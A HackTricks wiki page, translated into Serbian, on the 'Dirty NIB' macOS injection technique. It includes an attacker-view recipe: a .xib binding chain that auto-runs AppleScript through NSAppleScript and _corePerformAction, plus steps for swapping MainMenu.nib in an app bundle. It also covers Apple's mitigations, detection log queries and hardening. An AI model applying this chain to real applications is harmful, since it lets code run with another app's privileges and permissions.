# <span class="translation-source-anchor" id="macos-dirty-nib"></span>Прљави NIB за macOS

{{#include ../../../banners/hacktricks-training.md}}

Прљави NIB означава злоупотребу датотека Interface Builder-а (.xib/.nib) унутар потписаног пакета macOS апликације ради извршавања логике коју контролише нападач унутар циљног процеса, чиме се наслеђују његова права и TCC дозволе. Ову технику је првобитно документовао xpn (MDSec), а касније су је уопштили и значајно проширили у Sector7-у, који су обрадили и Apple-ове мере ублажавања у macOS-у 13 Ventura и macOS-у 14 Sonoma.<sup>[[1]](#references)[[2]](#references)</sup> За позадину и детаљнију анализу погледајте референце на крају.

> Укратко
> • Пре macOS-а 13 Ventura: замена датотеке MainMenu.nib у пакету (или друге NIB датотеке која се учитава при покретању) могла је поуздано да омогући убацивање кода у процес, а често и ескалацију привилегија.  
> • Од macOS-а 13 (Ventura), уз побољшања у macOS-у 14 (Sonoma): дубинска провера при првом покретању, заштита пакета, ограничења покретања (Launch Constraints) и нова TCC дозвола „Управљање апликацијама“ у великој мери спречавају накнадно мењање NIB датотека од стране неповезаних апликација. Напади и даље могу бити изводљиви у специфичним случајевима (нпр. алати истог програмера који мењају његове сопствене апликације или терминали којима је корисник одобрио управљање апликацијама/пун приступ диску).

## <span class="translation-source-anchor" id="what-are-nibxib-files"></span>Шта су NIB/XIB датотеке

NIB датотеке (скраћено од NeXT Interface Builder) су серијализовани графови UI објеката које користе апликације засноване на AppKit-у. Савремени Xcode чува изменљиве XML датотеке .xib које се приликом изградње компајлирају у .nib. Типична апликација учитава главни кориснички интерфејс преко `NSApplicationMain()`, који чита кључ `NSMainNibFile` из Info.plist датотеке апликације и током извршавања инстанцира граф објеката.

Кључне тачке које омогућавају напад:
- Учитавање NIB-а инстанцира произвољне Objective‑C класе без захтева да буду усклађене са NSSecureCoding-ом (Apple-ов учитавач NIB-а прелази на `init`/`initWithFrame:` када `initWithCoder:` није доступан).
- Cocoa Bindings се могу злоупотребити за позивање метода током инстанцирања NIB-а, укључујући и ланчане позиве за које није потребна интеракција корисника.


## <span class="translation-source-anchor" id="dirty-nib-injection-process-attacker-view"></span>Поступак убацивања прљавог NIB-а (из угла нападача)

Класични поступак пре Ventura-е:
1) Направите злонамерну датотеку .xib
- Додајте објекат `NSAppleScript` (или друге класе које могу послужити као „гаджет“, као што је `NSTask`).
- Додајте `NSTextField` чији наслов садржи корисни терет (нпр. AppleScript или аргументе команде).
- Додајте један или више објеката `NSMenuItem` повезаних преко везања тако да позивају методе на циљном објекту.

2) Аутоматско покретање без кликова корисника
- Користите везања да поставите циљ/селектор ставке менија, а затим позовите приватни метод `_corePerformAction` како би се радња аутоматски покренула при учитавању NIB-а. Тако корисник не мора да кликне на дугме.

Минимални пример ланца аутоматског покретања унутар датотеке .xib (скраћен ради јасноће):
```xml
<objects>
  <customObject id="A1" customClass="NSAppleScript"/>
  <textField id="A2" title="display dialog \"PWND\""/>
  <!-- Menu item that will call -initWithSource: on NSAppleScript with A2.title -->
  <menuItem id="C1">
    <connections>
      <binding name="target" destination="A1"/>
      <binding name="selector" keyPath="initWithSource:"/>
      <binding name="Argument" destination="A2" keyPath="title"/>
    </connections>
  </menuItem>
  <!-- Menu item that will call -executeAndReturnError: on NSAppleScript -->
  <menuItem id="C2">
    <connections>
      <binding name="target" destination="A1"/>
      <binding name="selector" keyPath="executeAndReturnError:"/>
    </connections>
  </menuItem>
  <!-- Triggers that auto‑press the above menu items at load time -->
  <menuItem id="T1"><connections><binding keyPath="_corePerformAction" destination="C1"/></connections></menuItem>
  <menuItem id="T2"><connections><binding keyPath="_corePerformAction" destination="C2"/></connections></menuItem>
</objects>
```
Ово омогућава извршавање произвољног AppleScript-а у циљном процесу приликом учитавања NIB-а.<sup>[[1]](#references)</sup> Напреднији ланци могу:
- Instancirajte proizvoljne klase AppKit-a (npr. `NSTask`) i pozivajte metode bez argumenata, kao što je `-launch`.
- Pozivajte proizvoljne selektore sa objektima kao argumentima pomoću prethodno opisanog trika sa vezivanjem.
- Učitajte AppleScriptObjC.framework da biste ostvarili vezu sa Objective-C-jem i pozivali čak i odabrane C API-je.
- Na starijim sistemima koji još sadrže Python.framework, ostvarite vezu sa Pythonom, a zatim pomoću `ctypes` pozivajte proizvoljne C funkcije (istraživanje kompanije Sector7).<sup>[[2]](#references)</sup>

3) Zamenite nib datoteku aplikacije
- Kopirajte target.app na lokaciju sa dozvolom za upis, zamenite, na primer, `Contents/Resources/MainMenu.nib` zlonamernom nib datotekom i pokrenite target.app. Pre Vent ure, nakon jednokratne Gatekeeper procene, pri narednim pokretanjima obavljale su se samo površne provere potpisa, pa se resursi koji nisu izvršni (kao što je .nib) nisu ponovo proveravali.

Primer AppleScript korisnog tereta za vidljivi test:
```applescript
set theDialogText to "PWND"
display dialog theDialogText
```


## <span class="translation-source-anchor" id="modern-macos-protections-venturamontereysonomasequoia"></span>Savremene zaštite macOS-a (Ventura/Monterey/Sonoma/Sequoia)

Apple je uveo nekoliko sistemskih mera ublažavanja koje znatno smanjuju izvodljivost napada Dirty NIB u savremenom macOS-u:<sup>[[2]](#references)</sup>
- Detaljna provera pri prvom pokretanju i zaštita paketa (macOS 13 Ventura)
  - Pri prvom pokretanju bilo koje aplikacije (sa karantinom ili bez njega), detaljna provera potpisa obuhvata sve resurse paketa. Nakon toga, paket postaje zaštićen: njegov sadržaj mogu da menjaju samo aplikacije istog programera (ili aplikacije kojima je to izričito dozvoljeno). Drugim aplikacijama potrebna je nova dozvola TCC-a „Upravljanje aplikacijama“ za upis u paket druge aplikacije.
- Ograničenja pokretanja (macOS 13 Ventura)
  - Sistemske aplikacije i aplikacije u paketu kompanije Apple ne mogu da se kopiraju na drugo mesto i pokreću; time se onemogućava pristup „kopiraj u /tmp, izmeni, pokreni“ za OS aplikacije.
- Poboljšanja u macOS-u 14 Sonoma
  - Apple je pooštrio Upravljanje aplikacijama i otklonio poznate načine zaobilaženja (npr. CVE-2023-40450) na koje je ukazao Sector7. Python.framework je uklonjen ranije (u macOS-u 12.3), čime su prekinuti neki lanci eskalacije privilegija.
- Promene u Gatekeeper-u/karantinu
  - Širu raspravu o Gatekeeper-u, poreklu aplikacija i promenama u proceni koje su uticale na ovu tehniku potražite na stranici navedenoj ispod.

> Praktične posledice
> • Na Ventura+ uglavnom ne možete da menjate .nib datoteku aplikacije treće strane, osim ako vaš proces nema dozvolu za Upravljanje aplikacijama ili nije potpisan istim Team ID-jem kao ciljna aplikacija (npr. alati za programere).  
> • Dodeljivanje dozvole za Upravljanje aplikacijama ili Potpun pristup disku komandnim okruženjima/terminalima efektivno ponovo otvara ovu površinu za napad za sve što može da izvršava kod u kontekstu tog terminala.


### <span class="translation-source-anchor" id="addressing-launch-constraints"></span>Rešavanje ograničenja pokretanja

Ograničenja pokretanja od Ventura verzije nadalje sprečavaju pokretanje mnogih Apple aplikacija sa lokacija koje nisu podrazumevane. Ako ste se oslanjali na tokove rada pre Ventura verzije, poput kopiranja Apple aplikacije u privremeni direktorijum, izmene datoteke `MainMenu.nib` i njenog pokretanja, očekujte da to neće raditi u verzijama >= 13.0.


## <span class="translation-source-anchor" id="enumerating-targets-and-nibs-useful-for-research--legacy-systems"></span>Pronalaženje ciljnih aplikacija i nib datoteka (korisno za istraživanje / nasleđene sisteme)

- Pronađite aplikacije čiji se interfejs zasniva na nib datotekama:
```bash
find /Applications -maxdepth 2 -name Info.plist -exec sh -c \
  'for p; do if /usr/libexec/PlistBuddy -c "Print :NSMainNibFile" "$p" >/dev/null 2>&1; \
   then echo "[+] $(dirname "$p") uses NSMainNibFile=$( /usr/libexec/PlistBuddy -c "Print :NSMainNibFile" "$p" )"; fi; done' sh {} +
```
- Pronađite potencijalne nib resurse unutar paketa aplikacije:
```bash
find target.app -type f \( -name "*.nib" -o -name "*.xib" \) -print
```
- Detaljno proverite potpis koda (provera neće uspeti ako ste menjali resurse, a zatim ih niste ponovo potpisali):
```bash
codesign --verify --deep --strict --verbose=4 target.app
```

> Napomena: Na savremenom macOS-u zaštita paketa/TCC takođe će vam onemogućiti upisivanje u paket druge aplikacije bez odgovarajućeg ovlašćenja.


## <span class="translation-source-anchor" id="detection-and-dfir-tips"></span>Saveti za otkrivanje i DFIR

- Nadgledanje integriteta datoteka u resursima paketa
  - Pratite promene vrednosti `Contents/Resources/*.nib` i drugih resursa koji nisu izvršne datoteke u instaliranim aplikacijama.
- Objedinjeni dnevnici i ponašanje procesa
  - Nadgledajte neočekivano izvršavanje AppleScripta unutar GUI aplikacija, kao i procese koji učitavaju AppleScriptObjC ili Python.framework. Primer:
    ```bash
    log stream --info --predicate 'processImagePath CONTAINS[cd] ".app/Contents/MacOS/" AND (eventMessage CONTAINS[cd] "AppleScript" OR eventMessage CONTAINS[cd] "loadAppleScriptObjectiveCScripts")'
    ```
- Proaktivne procene
  - Povremeno pokrenite `codesign --verify --deep` za kritične aplikacije da biste bili sigurni da su resursi ostali netaknuti.
- Kontekst privilegija
  - Proverite ko ili šta ima TCC dozvolu „Upravljanje aplikacijama“ ili puni pristup disku (naročito terminali i agenti za upravljanje). Uklanjanjem tih dozvola iz ljuski opšte namene sprečava se jednostavno ponovno omogućavanje izmena u stilu Dirty NIB.


## <span class="translation-source-anchor" id="defensive-hardening-developers-and-defenders"></span>Ojačavanje odbrane (za programere i stručnjake za bezbednost)

- Dajte prednost programskom kreiranju interfejsa ili ograničite ono što se instancira iz nib datoteka. Izbegavajte uključivanje moćnih klasa (npr. `NSTask`) u nib grafove i izbegavajte povezivanja koja posredno pozivaju selektore na proizvoljnim objektima.
- Koristite ojačano izvršno okruženje sa proverom biblioteka (što je već standard za savremene aplikacije). Iako to samo po sebi ne sprečava ubacivanje nib datoteka, blokira jednostavno učitavanje izvornog koda i primorava napadače da koriste samo skriptne korisne sadržaje.
- Nemojte tražiti niti se oslanjati na široke dozvole za upravljanje aplikacijama u alatima opšte namene. Ako MDM zahteva upravljanje aplikacijama, odvojite taj kontekst od ljuski kojima upravljaju korisnici.
- Redovno proveravajte integritet paketa svoje aplikacije i obezbedite da mehanizmi za ažuriranje sami popravljaju resurse paketa.


## <span class="translation-source-anchor" id="related-reading-in-hacktricks"></span>Povezano štivo na HackTricks-u

Saznajte više o Gatekeeper-u, karantinu i promenama porekla koje utiču na ovu tehniku:

{{#ref}}
../macos-security-protections/macos-gatekeeper.md
{{#endref}}


## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [xpn – DirtyNIB (originalni opis sa primerom za Pages)](https://blog.xpnsec.com/dirtynib/)
- [2] [Sector7 – Prikaz ubrizgavanja procesa: iskorišćavanje svih macOS aplikacija pomoću nib datoteka (5. april 2024.)](https://sector7.computest.nl/post/2024-04-bringing-process-injection-into-view-exploiting-all-macos-apps-using-nib-files/)

{{#include ../../../banners/hacktricks-training.md}}
